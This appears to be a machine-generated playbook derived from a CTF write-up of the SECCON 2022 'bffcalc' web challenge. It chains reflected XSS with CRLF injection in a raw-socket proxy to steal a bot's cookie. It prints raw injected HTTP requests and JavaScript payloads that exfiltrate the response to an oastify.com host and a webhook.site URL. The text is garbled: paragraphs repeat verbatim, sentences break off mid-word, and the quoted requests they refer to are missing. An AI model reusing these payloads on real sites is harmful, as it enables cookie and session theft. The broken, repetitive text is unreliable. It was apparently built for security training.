# bffcalc

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F851B2CA95990DF1`
> Repository: justcatthefish/ctf-writeups
> Original path: 2022-11-12-SECCONQuals/bffcalc/README.md
> Source: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2022-11-12-SECCONQuals/bffcalc/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** 2022 11 12 SECCONQuals
**Difficulty:** 

## Description

The target application was evaluating our code if it matched this very strict allowlist: ALLOWED_CHARS = "0123456789+-*/ ". Otherwise, our expression was reflected back with text/html content-type which gave us a free XSS. There were 5 containers in this task: nginx - reverse proxy which would forward the traffic either to bff or to report container bff - simple cherrypy web application which would respond with all the HTMLs and forward our expressions to backend backend - a cherrypy web application which would evaluate our expressions report - a Node.js app that would forward the URLs to visit to the bot container bot - which suggested a client-side exploit The flag was inside bot's cookie

## Concept

The target application was evaluating our code if it matched this very strict allowlist: ALLOWED_CHARS = "0123456789+-*/ ". Otherwise, our expression was reflected back with text/html content-type which gave us a free XSS. There were 5 containers in this task: nginx - reverse proxy which would forward the traffic either to bff or to report container bff - simple cherrypy web application which would respond with all the HTMLs and forward our expressions to backend backend - a cherrypy web application which would evaluate our expressions report - a Node.js app that would forward the URLs to visit to the bot container bot - which suggested a client-side exploit The flag was inside bot's cookie

## Objective

Reproduce the documented solution for bffcalc and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The target
- The flow
- CRLF
- CRLF (command 2)

## Phases

### analysis: The target

The target application was evaluating our code if it matched this very strict allowlist: ALLOWED_CHARS = "0123456789+-*/ ". Otherwise, our expression was reflected back with text/html content-type which gave us a free XSS. There were 5 containers in this task: nginx - reverse proxy which would forward the traffic either to bff or to report container bff - simple cherrypy web application which would respond with all the HTMLs and forward our expressions to backend backend - a cherrypy web applica

```py
import cherrypy

class Root(object):
    ALLOWED_CHARS = "0123456789+-*/ "

    @cherrypy.expose
    def default(self, *args, **kwargs):
        print(self, args, kwargs)
        expr = str(kwargs.get("expr", 42))
        if len(expr) < 50 and all(c in self.ALLOWED_CHARS for c in expr):
            return str(eval(expr))
        return expr

cherrypy.config.update({"engine.autoreload.on": False})
cherrypy.server.unsubscribe()
cherrypy.engine.start()
app = cherrypy.tree.mount(Root())
```

### analysis: The flow

The expression was distributed from nginx to bff to backend. The request from backend to bff was constucted on raw socket which was just too simple to be robust:

```py
def proxy(req) -> str:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect(("backend", 3000))
    sock.settimeout(1)

    payload = ""
    method = req.method
    path = req.path_info
    if req.query_string:
        path += "?" + req.query_string
    payload += f"{method} {path} HTTP/1.1\r\n"
    for k, v in req.headers.items():
        payload += f"{k}: {v}\r\n"
    payload += "\r\n"
    with open('/app/mylog.txt', 'a') as logfile:
        logfile.write(f'\n\n{payload}')

    sock.send(payload.encode())
    time.sleep(.3)
    try:
        data = sock.recv(4096)
        body = data.split(b"\r\n\r\n", 1)[1].decode()
    except (IndexError, TimeoutError) as e:
        print(e)
        body = str(e)
    return body
```

### analysis: CRLF

Indeed, there was CRLF injection in the request path. If we sent a request like this: Where the path after URL-decoding is: Then 255 characters following the path in the original request would be understood by the server as the part of the expr parameter and thus reflected in the response. We can exfiltrate this using the following JS:

Documented artifact:
POST /api%20HTTP/1.1%0d%0aHost:whatever%0d%0aContent-Type:application/x-www-form-urlencoded%0d%0aContent-Length:260%0d%0aConnection:close%0d%0a%0d%0aexpr= HTTP/1.1
Host: bffcalc.seccon.games:3000
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.5304.63 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Accept-Encoding: gzip, deflate
Accept-Language: en-GB,en-US;q=0.9,en;q=0.8
Content-Length: 0
Connection: close

**Expected:** HTTP/1.1 200 OK
Server: nginx/1.23.2
Date: Sat, 12 Nov 2022 12:20:27 GMT
Content-Type: text/html;charset=utf-8
Content-Length: 255
Connection: close
Via: waitress

 HTTP/1.1
Remote-Addr: {target_ip}
Remote-Host: {target_ip}
Connection: upgrade
Host: bffcalc.seccon.games
X-Real-Ip: {target_ip}
X-Forwarded-For: {target_ip}
X-Forwarded-Proto: http
Content-Length: 0
Cache-Control: max-age=0
Upgrade-Insecure-Requ

### analysis: CRLF (command 2)

Indeed, there was CRLF injection in the request path. If we sent a request like this: Where the path after URL-decoding is: Then 255 characters following the path in the original request would be understood by the server as the part of the expr parameter and thus reflected in the response. We can exfiltrate this using the following JS:

```bash
/api HTTP/1.1
Host:whatever
Content-Type:application/x-www-form-urlencoded
Content-Length:260
Connection:close

expr=
```

**Expected:** HTTP/1.1 200 OK
Server: nginx/1.23.2
Date: Sat, 12 Nov 2022 12:20:27 GMT
Content-Type: text/html;charset=utf-8
Content-Length: 255
Connection: close
Via: waitress

 HTTP/1.1
Remote-Addr: {target_ip}
Remote-Host: {target_ip}
Connection: upgrade
Host: bffcalc.seccon.games
X-Real-Ip: {target_ip}
X-Forwarded-For: {target_ip}
X-Forwarded-Proto: http
Content-Length: 0
Cache-Control: max-age=0
Upgrade-Insecure-Requ

### analysis: CRLF (command 3)

Indeed, there was CRLF injection in the request path. If we sent a request like this: Where the path after URL-decoding is: Then 255 characters following the path in the original request would be understood by the server as the part of the expr parameter and thus reflected in the response. We can exfiltrate this using the following JS:

```js
var xhr = new XMLHttpRequest(); 
xhr.open("POST", "http://nginx:3000/%20HTTP/1.1%0d%0aHost:whatever%0d%0aContent-Type:application/x-www-form-urlencoded%0d%0aContent-Length:460%0d%0aConnection:keep-alive%0d%0a%0d%0aexpr=", true); 
xhr.withCredentials = true; 
xhr.onreadystatechange = () => {
    navigator.sendBeacon("http://wnnyfbre9v804argec3hmvteh5nwbnzc.oastify.com/", xhr.response) 
}; 
xhr.send();
```

**Expected:** HTTP/1.1 200 OK
Server: nginx/1.23.2
Date: Sat, 12 Nov 2022 12:20:27 GMT
Content-Type: text/html;charset=utf-8
Content-Length: 255
Connection: close
Via: waitress

 HTTP/1.1
Remote-Addr: {target_ip}
Remote-Host: {target_ip}
Connection: upgrade
Host: bffcalc.seccon.games
X-Real-Ip: {target_ip}
X-Forwarded-For: {target_ip}
X-Forwarded-Proto: http
Content-Length: 0
Cache-Control: max-age=0
Upgrade-Insecure-Requ

### analysis: Problematic semicolons

However, the problem was that the request body also included some ; which are treated by the cherrypy as the parameter separator. The semicolon in the User-agent header would terminate our expr parameter. Because the Cookie header was after the User-agent, it didn't make it into the response. To make the cookie part of the expr, we had to inject another expr= somewhere between a semicolon and the cookie header. Semicolons were also inside Accept-* headers. We injected it inside the Referer heade

```js
fetch(
  'http://nginx:3000/api%20HTTP/1.1%0d%0aHost:whatever%0d%0aContent-Type:application/x-www-form-urlencoded%0d%0aContent-Length:510%0d%0aConnection:close%0d%0a%0d%0a',
  {
    method: 'POST',
    referrer: 'http://nginx:3000/api?;expr=1',
    credentials: 'include',
    headers: { 'Accept-Language': 'null', 'Accept-Encoding': 'gzip' },
  }
)
  .then((e) => e.text())
  .then(
    (e) =>
      console.log(e) ||
      navigator.sendBeacon(
        'https://webhook.site/889b2f97-a60a-486a-aa85-628d0153150b',
        e
      )
  )
```

### analysis: Problematic semicolons (command 2)

However, the problem was that the request body also included some ; which are treated by the cherrypy as the parameter separator. The semicolon in the User-agent header would terminate our expr parameter. Because the Cookie header was after the User-agent, it didn't make it into the response. To make the cookie part of the expr, we had to inject another expr= somewhere between a semicolon and the cookie header. Semicolons were also inside Accept-* headers. We injected it inside the Referer heade

Documented artifact:

### analysis: Problematic semicolons (command 3)

However, the problem was that the request body also included some ; which are treated by the cherrypy as the parameter separator. The semicolon in the User-agent header would terminate our expr parameter. Because the Cookie header was after the User-agent, it didn't make it into the response. To make the cookie part of the expr, we had to inject another expr= somewhere between a semicolon and the cookie header. Semicolons were also inside Accept-* headers. We injected it inside the Referer heade

Documented artifact:
<REDACTED_FLAG>

## Source

- Repository: `justcatthefish/ctf-writeups`
- Path: `2022-11-12-SECCONQuals/bffcalc/README.md`
- Commit: `a4f88dd9865412f41b1981fa88e5893db01e20cc`
- URL: https://github.com/justcatthefish/ctf-writeups/blob/a4f88dd9865412f41b1981fa88e5893db01e20cc/2022-11-12-SECCONQuals/bffcalc/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
